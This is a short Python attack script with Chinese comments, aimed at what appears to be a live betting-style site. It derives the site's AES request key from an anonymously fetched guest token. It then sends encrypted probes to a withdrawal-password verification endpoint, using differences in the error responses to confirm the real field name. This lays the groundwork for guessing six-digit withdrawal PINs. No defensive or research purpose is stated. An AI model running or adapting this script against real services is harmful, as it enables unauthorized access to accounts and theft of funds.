#!/usr/bin/env python3
# 判据脚本：3 发定字段真名（siteCode 2798 及同族站点）
import base64, hashlib, json, time, uuid, requests
from Crypto.Cipher import AES

GUEST = "b2e3d672-9d88-47a7-81b4-9d7ffc62054f"   # GET /hall/api/gohal/getSysInfo?siteCode=2798 匿名取得
IV = b"5421698523412578"
KEY = hashlib.md5((GUEST + hashlib.md5(GUEST.encode()).hexdigest()).encode()).hexdigest()[2:18].encode()
# 注意：该值在本站 == 46233ef7d5e864a0，不要当成两把不同的 key

def enc(o):
    raw = json.dumps(o, separators=(",", ":")).encode()
    raw += b"\x00" * (16 - len(raw) % 16)
    return base64.b64encode(AES.new(KEY, AES.MODE_CBC, IV).encrypt(raw)).decode()

def probe(body):
    h = {"token": GUEST, "sitecode": "2798", "currency": "CNY", "language": "zh",
         "platformtype": "5", "osType": "0", "x-data-mode": "chipher",
         "content-type": "text/plain", "x-request-id": str(uuid.uuid4())}
    s = requests.Session(); s.trust_env = False; s.proxies = {"http": None, "https": None}
    r = s.post("https://h2q9w4x.hxwzpn9471.xyz/hall/api/finance/certify/verifyWithdrawalPasswordV2",
               headers=h, data=enc(body), timeout=25, verify=False)
    return r.status_code, len(r.text), r.text

# A) 真名 + 6 位数字  -> 72B {"errorCode":4105423,"code":423,"msg":"提现密码错误"}  = 字段真名成立 + 进入真实比对
# B) 真名 + 非 6 位    -> 64B {"errorCode":41050,"msg":"密码长度必须6位"}            = 格式门在前
# C) 假名 + 6 位数字  -> 64B 同上                                                    = 字段未绑定
for tag, b in [("TRUE_6digit", {"withdrawalPassword": "123456"}),
               ("TRUE_badfmt", {"withdrawalPassword": "abc"}),
               ("FAKE_6digit", {"withdraw_pass": "123456"})]:
    print(tag, probe(b)); time.sleep(3.5)